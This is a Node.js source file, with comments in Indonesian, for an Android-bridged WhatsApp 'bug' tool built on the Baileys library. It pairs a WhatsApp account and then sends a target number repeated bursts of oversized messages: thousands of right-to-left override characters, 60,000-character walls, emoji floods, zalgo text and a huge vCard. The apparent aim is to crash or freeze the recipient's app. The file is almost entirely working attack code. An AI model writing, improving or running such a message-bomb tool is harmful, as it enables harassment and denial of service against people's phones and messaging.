const {
  default: makeWASocket,
  useMultiFileAuthState,
  fetchLatestBaileysVersion,
  DisconnectReason,
} = require('@whiskeysockets/baileys');
const { Boom } = require('@hapi/boom');
const pino = require('pino');
const path = require('path');
const fs = require('fs');

const logger = pino({ level: 'silent' });
const AUTH_DIR = path.join(process.env.FILES_DIR || '.', 'wa_auth');

let sock = null;
let linked = false;

// ---------- payload ----------
function genZalgo(text, intensity = 12) {
  const marks = [];
  for (let c = 0x0300; c <= 0x036f; c++) marks.push(String.fromCharCode(c));
  let out = '';
  for (const ch of text) {
    out += ch;
    const n = 3 + Math.floor(Math.random() * (intensity - 2));
    for (let i = 0; i < n; i++) out += marks[Math.floor(Math.random() * marks.length)];
  }
  return out;
}

const PAYLOADS = {
  rtl:   () => '\u202e'.repeat(20000),
  wall:  () => 'A'.repeat(60000),
  emoji: () => '🤯'.repeat(8000),
  zalgo: () => genZalgo('BUG WA '.repeat(400)),
  mix:   () => '\u202e'.repeat(4000) + 'A'.repeat(20000) + '🤯'.repeat(1500),
  vcard: () => 'BEGIN:VCARD\nVERSION:3.0\nFN:' + 'X'.repeat(50000) + '\nEND:VCARD',
};

// ---------- socket ----------
async function startSocket() {
  if (!fs.existsSync(AUTH_DIR)) fs.mkdirSync(AUTH_DIR, { recursive: true });
  const { state, saveCreds } = await useMultiFileAuthState(AUTH_DIR);
  const { version } = await fetchLatestBaileysVersion();

  sock = makeWASocket({
    version,
    logger,
    auth: state,
    printQRInTerminal: false,
    browser: ['WA Bug', 'Chrome', '1.0'],
  });

  sock.ev.on('creds.update', saveCreds);

  sock.ev.on('connection.update', (upd) => {
    const { connection, lastDisconnect } = upd;
    if (connection === 'open') {
      linked = true;
      global.__waBridge?.onEvent({ type: 'linked' });
    }
    if (connection === 'close') {
      const code = new Boom(lastDisconnect?.error)?.output?.statusCode;
      linked = false;
      if (code !== DisconnectReason.loggedOut) {
        setTimeout(startSocket, 3000);
      } else {
        global.__waBridge?.onEvent({ type: 'logged_out' });
      }
    }
  });

  return sock;
}

// ---------- request pairing code ----------
async function requestPairing(phone) {
  if (!sock) await startSocket();
  const clean = String(phone).replace(/\D/g, '');
  const code = await sock.requestPairingCode(clean);
  return code; // format "ABCD-EFGH"
}

// ---------- send burst ----------
async function sendBurst(target, kind, count, delayMs) {
  if (!linked) throw new Error('Belum ter-link ke WhatsApp');
  const gen = PAYLOADS[kind];
  if (!gen) throw new Error('kind tidak dikenal: ' + kind);

  const jid = target.replace(/\D/g, '') + '@s.whatsapp.net';
  for (let i = 1; i <= count; i++) {
    try {
      await sock.sendMessage(jid, { text: gen() });
      global.__waBridge?.onEvent({ type: 'sent', i, total: count });
    } catch (e) {
      global.__waBridge?.onEvent({ type: 'error', i, msg: String(e) });
    }
    await new Promise((r) => setTimeout(r, delayMs));
  }
  return true;
}

// ---------- bridge untuk Android ----------
// Android memanggil window.__v.call(...) via injected JS.
global.__v = {
  pair: async (phone) => {
    try {
      const code = await requestPairing(phone);
      global.__waBridge?.onEvent({ type: 'pairing_code', code });
      return code;
    } catch (e) {
      global.__waBridge?.onEvent({ type: 'error', msg: String(e) });
      throw e;
    }
  },
  send: async (target, kind, count, delayMs) => {
    await sendBurst(target, kind, Number(count), Number(delayMs));
    return 'ok';
  },
  status: () => (linked ? 'linked' : 'unlinked'),
};
// --- Jembatan NodeMobile ke Java ---
if (typeof process !== 'undefined' && process.channel) {
  process.channel.on('message', (msg) => {
    try {
      const cmd = JSON.parse(msg);
      if (cmd.channel === 'pair') {
        requestPairing(cmd.data).then(code => {
          process.channel.send(JSON.stringify({ type: 'pairing_code', code }));
        }).catch(e => {
          process.channel.send(JSON.stringify({ type: 'error', msg: String(e) }));
        });
      } 
      else if (cmd.channel === 'send') {
        const args = JSON.parse(cmd.data);
        sendBurst(args.target, args.kind, args.count, args.delay).then(() => {
          process.channel.send(JSON.stringify({ type: 'sent', msg: 'Selesai' }));
        }).catch(e => {
          process.channel.send(JSON.stringify({ type: 'error', msg: String(e) }));
        });
      }
      else if (cmd.channel === 'status') {
        process.channel.send(JSON.stringify({ type: 'status', linked }));
      }
    } catch (e) {
      process.channel.send(JSON.stringify({ type: 'error', msg: 'JSON Parse Error: ' + e.message }));
    }
  });
}
// ---------- boot ----------
startSocket().then(() => {
  global.__waBridge?.onEvent({ type: 'ready' });
}).catch((e) => {
  global.__waBridge?.onEvent({ type: 'error', msg: String(e) });
});
